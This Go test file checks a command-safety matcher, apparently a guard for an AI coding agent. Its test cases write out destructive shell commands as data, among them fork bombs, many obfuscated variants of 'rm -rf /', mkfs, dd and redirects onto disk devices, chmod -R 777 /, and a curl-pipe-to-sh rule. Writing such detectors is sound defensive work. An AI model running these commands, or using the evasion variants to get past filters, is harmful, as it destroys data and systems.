package claudecode

import "testing"

func TestEnhancedSafetyRulesMatchDangerousCommands(t *testing.T) {
	cases := []struct {
		rule string
		cmd  string
	}{
		{RuleForkBomb, `:(){ :|:& };:`},
		{RuleForkBomb, `bomb(){ bomb|bomb& };bomb`},
		{RuleForkBomb, `x(){x|x&};x`},
		{RuleForkBomb, "foo() {\n  foo | foo &\n}\nfoo"},
		{RuleForkBomb, `function boom { boom | boom & }; boom`},
		{RuleForkBomb, `perl -e 'fork while fork'`},
		{RuleForkBomb, `python3 -c 'import os
while True: os.fork()'`},
		{RuleForkBomb, `ruby -e 'loop { fork }'`},
		{RuleRmRF, `rm -rf /`},
		{RuleRmRF, `rm -fr /tmp/x`},
		{RuleRmRF, `rm -Rf /`},
		{RuleRmRF, `rm -r -f /var`},
		{RuleRmRF, `rm --recursive --force /`},
		{RuleRmRF, `rm --no-preserve-root -rf /`},
		{RuleRmRF, `rm / -rf`},
		{RuleRmRF, `/bin/rm -rf /`},
		{RuleRmRF, `busybox rm -rf /`},
		{RuleRmRF, `sudo rm -rf /`},
		{RuleRmRF, `env FOO=1 rm -rf /`},
		{RuleRmRF, `r""m -rf /`},
		{RuleRmRF, `r\m -rf /`},
		{RuleRmRF, `"rm" "-rf" "/"`},
		{RuleRmRF, `rm${IFS}-rf${IFS}/`},
		{RuleRmRF, `a=rm; $a -rf /`},
		{RuleRmRF, `x="-rf"; rm $x /`},
		{RuleRmRF, `echo hi; rm -rf /`},
		{RuleRmRF, `true && rm -rf /`},
		{RuleRmRF, `echo hi | rm -rf /`},
		{RuleRmRF, `echo $(rm -rf /)`},
		{RuleRmRF, "echo `rm -rf /`"},
		{RuleRmRF, `sh -c 'rm -rf /'`},
		{RuleRmRF, `bash -lc "rm -Rf /"`},
		{RuleRmRF, `eval "rm -rf /"`},
		{RuleRmRF, `find / -exec rm -rf {} \;`},
		{RuleRmRF, `xargs rm -rf`},
		{RuleMkfs, `mkfs.ext4 /dev/sdb1`},
		{RuleMkfs, `/sbin/mkfs -t ext4 /dev/sdb1`},
		{RuleMkfs, `mkfs /dev/sda1`},
		{RuleDDDisk, `dd if=/dev/zero of=/dev/sda bs=1M`},
		{RuleDDDisk, `dd of=/dev/nvme0n1 if=/dev/zero`},
		{RuleRedirectDisk, `> /dev/sda`},
		{RuleRedirectDisk, `echo x >/dev/sdb`},
		{RuleRedirectDisk, `cat /dev/zero > /dev/sda`},
		{RuleRedirectDisk, `>> /dev/nvme0n1`},
		{RuleRedirectDisk, `sh -c 'echo x > /dev/sda'`},
		{RuleChmodRoot, `chmod -R 777 /`},
		{RuleChmodRoot, `chmod --recursive 0777 /`},
		{RuleChmodRoot, `chmod -R o+w /`},
	}
	cfg := EnhancedSafetyConfig{Rules: true}
	for _, tc := range cases {
		got, ok := MatchCommand(cfg, tc.cmd)
		if !ok || got != tc.rule {
			t.Errorf("MatchCommand(%q) = (%q, %v), want (%q, true)", tc.cmd, got, ok, tc.rule)
		}
	}
}

func TestEnhancedSafetyRulesIgnoreNormalCommands(t *testing.T) {
	cmds := []string{
		`rm -f /tmp/x`,
		`rm -r /tmp/x`,
		`rm file.txt`,
		`rm --force file.txt`,
		`echo rm -rf`,
		`git rm -rf cached`,
		`ls -la`,
		`cat README.md`,
		`go test ./...`,
		`dd if=/dev/zero of=/tmp/file bs=1M`,
		`echo x > /dev/null`,
		`echo x > /tmp/out`,
		`chmod -R 755 /`,
		`chmod 777 /tmp/x`,
		`chmod -R 777 /home/user`,
		`mkfs` + `_helper --help` + ` ` + `echo ok`,
		`function greet { echo hi; }`,
		`f(){ echo f; }`,
		`python3 -c 'print("fork")'`,
	}
	cfg := EnhancedSafetyConfig{Rules: true}
	for _, cmd := range cmds {
		if rule, ok := MatchCommand(cfg, cmd); ok {
			t.Errorf("MatchCommand(%q) = %q, want no match", cmd, rule)
		}
	}
}

func TestEnhancedSafetyRulesConfigurable(t *testing.T) {
	cfg := EnhancedSafetyConfig{Rules: true, DisabledRules: []string{RuleRmRF}}
	if _, ok := MatchCommand(cfg, `rm -rf /`); ok {
		t.Fatal("disabled rm-rf rule still matched")
	}
	if rule, ok := MatchCommand(cfg, `:(){ :|:& };:`); !ok || rule != RuleForkBomb {
		t.Fatalf("other rules should stay active, got (%q, %v)", rule, ok)
	}
	cfg2 := EnhancedSafetyConfig{Rules: true, ExtraRules: []ExtraRule{{Name: "curl-pipe-sh", Pattern: `curl[^\n]*\|[^\n]*sh`}}}
	if rule, ok := MatchCommand(cfg2, `curl http://x | sh`); !ok || rule != "curl-pipe-sh" {
		t.Fatalf("extra rule should match, got (%q, %v)", rule, ok)
	}
	cfg3 := EnhancedSafetyConfig{Rules: true, ExtraRules: []ExtraRule{{Name: "bad", Pattern: `(`}}}
	if _, ok := MatchCommand(cfg3, `rm -rf /`); !ok {
		t.Fatal("invalid extra rule must not break built-in rules")
	}
}

func TestEnhancedSafetyConfigParseDefaultsOff(t *testing.T) {
	var zero EnhancedSafetyConfig
	if zero.Active() {
		t.Fatal("zero config must be inactive (both switches off)")
	}
	if ParseEnhancedSafetyConfig(nil).Active() {
		t.Fatal("empty config must be inactive")
	}
	if ParseEnhancedSafetyConfig([]byte(`{bad json`)).Active() {
		t.Fatal("bad JSON must read as inactive")
	}
	cfg := ParseEnhancedSafetyConfig([]byte(`{"rules":true}`))
	if !cfg.Rules || cfg.LLMReview || !cfg.Active() {
		t.Fatalf("parsed config = %+v", cfg)
	}
}
